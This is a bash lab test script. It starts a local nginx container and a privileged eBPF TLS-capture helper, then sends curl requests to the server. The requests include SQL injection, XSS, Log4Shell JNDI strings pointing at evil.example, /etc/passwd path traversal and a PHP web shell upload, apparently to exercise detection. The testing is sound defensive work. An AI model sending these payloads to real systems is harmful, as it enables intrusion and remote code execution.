#!/bin/bash
# Functional lab test (inside WSL): nginx (image $1, default spike-nginx-u24) + helper + curl clients.
# usage: tls-func.sh [image] [profile: debug|release]
IMG=${1:-spike-nginx-u24}
PROF=${2:-debug}
NAME=tn-func
docker rm -f $NAME tlsh >/dev/null 2>&1
docker network inspect tls-net >/dev/null 2>&1 || docker network create tls-net >/dev/null
docker run -d --name $NAME --network tls-net --network-alias web $IMG >/dev/null
sleep 2
docker run -d --name tlsh --privileged --pid=host -v /sys/kernel/btf:/sys/kernel/btf:ro -v tyrosd-tls-target:/t:ro ebpf-spike-dev \
  /t/$PROF/tyrosecd tls helper --secs 30 --batch-ms 20 --include-uri >/dev/null
sleep 4
CL="docker run --rm --network tls-net spike-client"
$CL bash -c '
  U=https://web
  curl -sk --http1.1 $U/plain -o /dev/null
  curl -sk --http1.1 -X POST -d "user=a&id=1 union select 1,2,3-- -&password=hunter2hunter2" $U/post -o /dev/null
  curl -sk --http1.1 -X POST -H "Content-Type: application/json" -d "{\"a\":{\"b\":\"<script>alert(1)</script>\"},\"pw\":\"secret-value-123\"}" $U/post -o /dev/null
  curl -sk --http1.1 -H "X-Api-Version: \${jndi:ldap://evil.example/a}" $U/h -o /dev/null
  curl -sk --http1.1 -H "Referer: http://x/?q=../../etc/passwd" $U/r -o /dev/null
  curl -sk --http1.1 -X POST -H "Transfer-Encoding: chunked" -d "q=1 union select 1,2" $U/post -o /dev/null
  head -c 100000 /dev/zero | tr "\0" A > /tmp/big; curl -sk --http1.1 -X POST --data-binary @/tmp/big $U/post -o /dev/null
  curl -sk --http1.1 --form-string "c=<?php system(\$_GET[x]); ?>" -F "f=@/tmp/big;filename=shell.php" $U/up -o /dev/null
  curl -sk --http2 -X POST -d "q=1 union select 1,2,3-- -" $U/h2post -o /dev/null
  curl -sk --http2 -H "X-Test: \${jndi:ldap://h2.example/x}" $U/h2h -o /dev/null
  curl -sk --http1.1 "$U/a?x=1%20union%20select%201,2" -o /dev/null
  curl -sk --http1.1 $U/a $U/b $U/c -o /dev/null -o /dev/null -o /dev/null
  echo clients-done
'
sleep 3
docker stop -t 12 tlsh >/dev/null 2>&1
docker logs tlsh 2>&1 | cut -c1-600
echo "--- exit: $(docker inspect tlsh --format '{{.State.ExitCode}}')"
docker rm -f $NAME tlsh >/dev/null 2>&1
